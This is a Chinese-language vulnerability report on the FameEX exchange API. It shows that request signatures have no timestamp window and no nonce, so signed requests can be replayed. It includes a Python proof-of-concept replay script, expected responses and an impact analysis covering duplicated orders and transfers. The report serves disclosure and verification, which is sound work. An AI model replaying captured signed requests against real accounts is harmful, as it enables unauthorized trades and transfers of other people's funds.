# FameEX OpenAPI：签名不校验时间戳新鲜度 + 无 nonce → 可无限重放

## 1. 契约

- Host：`https://openapi.fameex.com`
- 路径族：`/sapi/v1/*`
- 头：`X-CH-APIKEY`、`X-CH-TS`（毫秒时间戳）、`X-CH-SIGN`
- 签名：
  ```text
  X-CH-SIGN = hex( HMAC-SHA256( secret, X-CH-TS + METHOD + request_path + body ) )
  ```
  - `request_path` **包含 query string**，例：`/sapi/v1/account/balance?symbols=USDT`
  - `body` 为原始 JSON 字符串；GET 时为空串
  - 结果是小写 hex
- 服务器时间：`GET /sapi/v1/time`（免签）

已确认服务端**只验签名内容**，不验：
- `X-CH-TS` 是否在合理时间窗内（30 天前、未来 +5s 均通过）
- 同一 `X-CH-TS + X-CH-SIGN` 是否被使用过（无 nonce / 无请求去重）

签名本身覆盖 method/path/query/body，因此**篡改不可行**，缺陷形态是**可重放**。

## 2. 复现脚本

```python
#!/usr/bin/env python3
"""FameEX OpenAPI 签名重放判定（只读，建议只打 /sapi/v1/account/balance 与 /sapi/v1/time）
用法: python3 fameex_openapi_replay.py <APIKEY> <SECRET>
"""
import hmac, hashlib, time, json, sys, urllib.request, urllib.error

HOST = "https://openapi.fameex.com"
OPENER = urllib.request.build_opener(urllib.request.ProxyHandler({}))  # 强制直连，忽略环境代理


def sign(secret: str, ts: int, method: str, path: str, body: str = "") -> str:
    msg = f"{ts}{method}{path}{body}"
    return hmac.new(secret.encode(), msg.encode(), hashlib.sha256).hexdigest()


def call(apikey, secret, method, path, body="", ts=None, bad_sign=None):
    ts = ts if ts is not None else int(time.time() * 1000)
    data = body.encode() if body else None
    req = urllib.request.Request(HOST + path, data=data, method=method)
    req.add_header("X-CH-APIKEY", apikey)
    req.add_header("X-CH-TS", str(ts))
    req.add_header("X-CH-SIGN", bad_sign if bad_sign else sign(secret, ts, method, path, body))
    if body:
        req.add_header("Content-Type", "application/json")
    try:
        with OPENER.open(req, timeout=15) as r:
            return r.status, r.read().decode()
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode()


def main():
    apikey, secret = sys.argv[1], sys.argv[2]
    path = "/sapi/v1/account/balance?symbols=USDT"
    now = int(time.time() * 1000)

    print("[0] server time:", call(apikey, secret, "GET", "/sapi/v1/time"))

    print("[1] 正控 当前ts    :", call(apikey, secret, "GET", path))
    print("[2] 错签名          :", call(apikey, secret, "GET", path, bad_sign="ab" * 32))

    for label, delta in [("-10min", 600_000), ("-1h", 3_600_000),
                         ("-1d", 86_400_000), ("-30d", 2_592_000_000)]:
        print(f"[3] ts={label:<7}:", call(apikey, secret, "GET", path, ts=now - delta))
    print("[3] ts=+5s         :", call(apikey, secret, "GET", path, ts=now + 5_000))

    # [4] 同一 ts + 同一 sign 连发两次
    fixed_ts = now - 86_400_000
    sg = sign(secret, fixed_ts, "GET", path)
    for i in (1, 2):
        print(f"[4] 固定ts+sign 第{i}次:", call(apikey, secret, "GET", path, ts=fixed_ts,
                                              bad_sign=sg))

    # [5] 签名覆盖性对照（期望全部 code 13，证明是"可重放"而非"可篡改"）
    tp = "/sapi/v1/order/test"
    bodyA = json.dumps({"symbol": "BTCUSDT", "side": "BUY", "type": "LIMIT",
                        "volume": "0.0001", "price": "10000"}, separators=(",", ":"))
    bodyB = json.dumps({"symbol": "BTCUSDT", "side": "BUY", "type": "LIMIT",
                        "volume": "0.1", "price": "10000"}, separators=(",", ":"))
    sA = sign(secret, fixed_ts, "POST", tp, bodyA)
    print("[5] bodyA 签名发 bodyB :", call(apikey, secret, "POST", tp, body=bodyB,
                                          ts=fixed_ts, bad_sign=sA))


if __name__ == "__main__":
    main()
```

## 3. 实测判据（原始回显）

| # | 动作 | 期望（存在缺陷时） |
|---|---|---|
| 1 | 当前 ms + 正确签名 GET `/sapi/v1/account/balance?symbols=USDT` | `200 {"code":0,"msg":"Success","data":{"balances":[]}}` |
| 2 | `X-CH-SIGN=abab...` | `200 {"code":13,"msg":"Signature verification failed"}` |
| 3 | ts = 当前-10min / -1h / -1d / **-30d**，各自重新签名 | 全部 `200 {"code":0}` ⇒ 无时间窗 |
| 3b | ts = 当前 **+5s** | `200 {"code":0}` ⇒ 无上限校验 |
| 4 | 同一 `X-CH-TS` + 同一 `X-CH-SIGN` 连续发 2 次 | 两次都 `200 {"code":0}` ⇒ 无 nonce/去重 |
| 5 | 用 bodyA 的签名发 bodyB / 改 price / 改 query / 追加 recvWindow | `200 {"code":13}` ⇒ 篡改不可行 |

补充分辨：服务端 `/sapi/v1/time` 与本机时钟偏差仅约 4 分钟，因此"30 天前的时间戳被接受"不可能是时钟漂移造成，只能是未做新鲜度校验。

证伪条件：若旧 ts 或重复的 ts+sign 被拒（签名错误 / 时间戳错误 / 409 等），本条不成立。

## 4. 影响

- 已签名请求一旦泄露（抓包、客户端/代理日志、代理商对接系统、日志平台、浏览器扩展），可**无限期、无限次**重放。
- 重放面覆盖同一 Key 有权限的全部接口；TRADE 类接口（如 `order/test`，以及实际下单/撤单/划转端点）同样过签名层，可造成重复下单、重复撤单、重复划转等资金相关副作用。
- 时间跨度不受限，意味着数年前抓到的包在今天仍有效。

## 5. 已知边界与坑

- Spot Key 打 `futuresopenapi` 的 `/fapi/v1/positionList|openOrders` 恒定 `{"code":"10002","msg":"Not logged in"}`；伪造 Key + 坏签名也是 10002，且自建账号 `futuresStatus=0`（未开合约户）。**跨市场重放本环境无法判定**，不要据此写结论。
- 权限边界仍需逐 Key 确认：只读 Key 只能重放只读端点；TRADE 权限才是资金面风险。
- 不要把真实下单/撤单端点当验证目标——用 `order/test` 与只读余额端点即可闭环。
- 走本地代理/TUN 会改写回显或返回非 JSON，脚本里已用 `ProxyHandler({})` 强制直连；curl 等价 `--noproxy '*'`。